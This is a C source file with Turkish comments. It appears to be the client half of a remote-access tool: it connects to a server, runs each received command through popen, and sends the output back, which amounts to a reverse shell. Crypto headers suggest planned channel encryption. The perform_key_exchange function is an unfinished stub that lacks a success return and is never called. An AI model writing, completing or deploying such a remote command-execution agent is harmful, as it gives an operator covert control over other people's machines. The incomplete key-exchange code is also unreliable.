#include "../../include/network.h"
#include <stdio.h>
#include <string.h>
#include "../../include/crypto.h"       // AES/RSA fonksiyonlarımız
#include <openssl/rand.h>               // RAND_bytes — random AES key üretmek için


static int perform_key_exchange(sock_t sockfd, crypto_ctx_t *crypto)
{
    uint8_t pubkey_buf[2048];
    uint32_t pubkey_len;

    if (net_recv_message(sockfd,pubkey_buf,sizeof(pubkey_buf), &pubkey_len) != NET_SUCCESS){
        return -1;
    }
}


int start_client(const char *host, uint16_t port)
{
    /* 1. Server'a bağlan */
    net_conn_t conn;
    net_status_t sttus;
    sttus = net_connect(&conn, host, port);
    if(sttus!= NET_SUCCESS){
        printf("Error:server bağlanılamadı %d\n", sttus);
        return -1;
    
    }


    /* 2. Ana döngü: komut al → çalıştır → sonucu gönder */
    char cmd_buffer[BUFFER_SIZE];
    char out_buffer[CMD_OUTPUT_SIZE];
    uint32_t recv_len;

    while (1) {

        sttus = net_recv_message(conn.socket_fd, cmd_buffer, sizeof(cmd_buffer), &recv_len);
        if(sttus != NET_SUCCESS){
            break;
        }
        FILE* fp = popen(cmd_buffer, "r");
        if (!fp) {
            snprintf(out_buffer, sizeof(out_buffer), "Komut calistirilamadi: %s", cmd_buffer);
        } else {
            size_t bytes_read = fread(out_buffer, 1, sizeof(out_buffer) - 1, fp);
            out_buffer[bytes_read] = '\0';
            pclose(fp);
        }
          
        net_send_message(conn.socket_fd, out_buffer, strlen(out_buffer)+1);

      

    }

    /* 3. Temizlik */
    net_close_connection(&conn);
    return 0;
}
